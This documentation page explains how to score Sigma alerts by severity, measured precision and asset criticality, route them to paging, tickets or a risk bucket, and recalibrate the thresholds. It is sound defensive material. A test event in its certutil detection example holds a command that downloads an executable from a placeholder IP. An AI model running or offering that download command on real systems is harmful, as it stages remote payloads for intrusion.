---
icon: tune
title: Risk scoring and routing
description: Score each alert from severity, measured precision and asset criticality, route it by score, and calibrate the thresholds against closed alerts.
---

A noisy medium rule on a kiosk can wake the person on call while a precise detection on a domain controller waits for a weekly review. That's a risk of routing alerts by `level` alone.

If you know how often each rule has identified the activity you were looking for and which machines you most want to protect, you can use both pieces of information to decide who gets woken up. We'll work through an example with made-up figures. To set your own thresholds, you'll need alerts your team has already investigated and closed.

> [!TIP] Page summary
> - Give every rule a `level` and a measured `precision`, and keep asset criticality in a lookup.
> - Compute `risk_score` in a pipeline template and route on it.
> - Let tier 1 rules page whatever their score, and recalibrate the thresholds every quarter.
> - Chain quiet rules in the risk bucket with a [correlation](/docs/correlation), and score tempo with a [model outside the SIEM](/docs/baselining).

## Scoring each alert

| Input | Source | Owner | Values |
| --- | --- | --- | --- |
| Severity | Sigma `level` | Rule author | `informational` 10, `low` 25, `medium` 50, `high` 75, `critical` 100 |
| Confidence | `precision`, true positives over closed alerts in 90 days, duplicates left out | Detection engineering | New rule 0.1, tuned behaviour rule 0.4, indicator of compromise (IOC) match 0.9 |
| Criticality | `asset_criticality` lookup on host or user | Asset or identity team | Workstation 1, server or admin 2, domain controller or tier-0 identity 3 |

With `risk_score = severity × precision × criticality`, the same tuned medium rule scores 60 on a domain controller and 20 on a laptop. Use closed tickets to measure precision so the score reflects how often the rule was right.

When you save a precision estimate, think about what happens to that value if someone renames the rule. A lookup by title will lose the link, and storing precision in a tag gives you text you'd need to convert to a number before you could use it in the calculation. Keep the number in a custom top-level key so a [pipeline template](/docs/data-quality/field-mapping#settings-per-rule) can read it as a custom attribute.

```sigma live targets="splunk" focus="5,12-14"
title: Certutil download
logsource:
  product: windows
  category: process_creation
precision: 0.4
detection:
  selection:
    Image|endswith: '\certutil.exe'
    CommandLine|contains: '-urlcache'
  condition: selection
level: medium
tags:
  - attack.t1105
  - attack.command-and-control
```
```json events
[
  {"_expect": true, "_note": "download", "Computer": "dc01.contoso.com", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -urlcache -split -f http://203.0.113.10/a.exe a.exe"},
  {"_expect": false, "_note": "certificate check", "Computer": "ws12.contoso.com", "Image": "C:\\Windows\\System32\\certutil.exe", "CommandLine": "certutil -verify cert.cer"}
]
```
```yaml pipeline target="splunk" focus="4-5,10-12,16-21"
name: Risk score and route
priority: 100
vars:
  precision: 0.1
  severity: {informational: 10, low: 25, medium: 50, high: 75, critical: 100}
postprocessing:
  - id: risk_score
    type: template
    template: |-
      {%- set sev = pipeline.vars.severity[rule.level.name | lower] -%}
      {%- set prec = rule.custom_attributes.get("precision", pipeline.vars.precision) -%}
      {%- set hunt = "detection.threat-hunting" in rule.tags | map("string") | list -%}
      {{ query }}
      | lookup asset_criticality host AS Computer OUTPUT criticality
      | eval risk_score={{ sev * prec }}*coalesce(criticality, 2)
      {% if hunt -%}
      | eval route="hunt"
      {%- elif rule.level.name == "INFORMATIONAL" -%}
      | eval route="risk"
      {%- else -%}
      | eval route=case(risk_score>=60, "page", risk_score>=30, "ticket", risk_score>=5, "risk", true(), "drop")
      {%- endif %}
```

Delete `precision` and compare the multiplier in the Splunk query. If the lookup returns 3 for a domain controller, a medium rule with the default of 0.1 scores 15, down from 60 at 0.4. In the routing table below, that moves the alert from a page to the risk bucket. A rule marked `level: informational` goes to `risk` so a [correlation](/docs/correlation) can still use the match.

## Routing by score

<Flow title="One alert from score to route" :steps="[
  { label: 'Alert', kind: 'event', sub: 'level, precision and asset from the lookup' },
  { label: 'risk_score', kind: 'field', sub: 'severity × precision × criticality', via: 'pipeline template', accent: true },
  { label: 'Route', kind: 'decision', branches: [
    { label: 'Page', kind: 'action', sub: '60 and above' },
    { label: 'Ticket', kind: 'action', sub: '30 to 59' },
    { label: 'Risk bucket', kind: 'action', sub: '5 to 29' },
    { label: 'Drop', kind: 'action', sub: 'below 5, rewrite the rule' },
  ] },
]" />

| Route | Score | Example (score) | Action |
| --- | --- | --- | --- |
| Page | 60 and above | `critical`, precision 0.4, domain controller (120) | On-call, minutes |
| Ticket | 30 to 59 | `medium`, precision 0.4, server (40) | security operations centre (SOC) queue, same day |
| Risk bucket | 5 to 29, or `informational` | Habit rule | Counted by correlations only |
| Hunt queue | `detection.threat-hunting` tag | SigmaHQ `rules-threat-hunting` rule | Weekly review by a hunter |
| Drop | Below 5 | `high`, precision 0.02, workstation (1.5) | Rewrite or delete the rule |

Review the alerts with the people on call and adjust the thresholds until they have time to investigate each page. If a rule keeps landing in drop, consider whether you could detect the behaviour higher up the [Pyramid of Pain](/docs/behaviour) or retire the rule.

## Calibrating the model

Suppose a rule produced four closed alerts in 90 days and one was a true positive. Its measured precision is 0.25. One more true positive would bring that up to 0.4, a large change for a single decision.

Choose how many closed alerts you'll need before you trust the estimate enough to replace the pipeline default. A rare but important rule may take years to reach that number.

The default for new rules in the table assumes the score reaches the risk bucket. Check that assumption for low-severity rules on workstations. At 25 × 0.1 × 1 the score is 2.5, below the cut-off of 5, so you'll need a separate way to review those matches during the trial.

| Case | Handling in this model |
| --- | --- |
| New rule, no closed alerts | Default precision 0.1, so it goes to the risk bucket or a ticket while it runs in shadow |
| Few closed alerts | Keep the default, and review every match by hand |
| Rule that fires once a year on real attacks | Route by [tier](/docs/detection-as-code#tiering-a-large-rule-set), since precision can't be measured |
| Asset missing from the lookup | `coalesce(criticality, 2)` treats it as a server, so an unknown host doesn't drop out of the queue |
| Closed as benign true positive | Counts against precision, since on-call still read the page. It calls for a [filter](/docs/filtering), where a false positive calls for a change to the rule, so track the two shares apart |
| Closing reasons left blank | Precision can't be computed, so make the reason a required field |

Each quarter, compare where alerts went with what the investigations found. Count true positives that arrived as tickets or in the risk bucket, then count pages closed as false positives. If an urgent case waited overnight, check whether you underestimated the asset's criticality or set the paging threshold too high. If people have started ignoring pages, check whether the threshold is too low.

Some alerts are urgent even if you have little history to go on. If you want the first match of a rule for [DCSync](/docs/deeper/dcsync) or a [honeytoken](/docs/deeper/honeytokens) to page someone, mark the rule as tier 1 and check that tier in the template before applying the score.

## References

- [Sigma rules specification: level](https://github.com/SigmaHQ/sigma-specification/blob/main/specification/sigma-rules-specification.md)
- [pySigma: processing pipelines](https://sigmahq-pysigma.readthedocs.io/en/latest/Processing_Pipelines.html)
- [Palantir: Alerting and Detection Strategy framework](https://github.com/palantir/alerting-detection-strategy-framework)
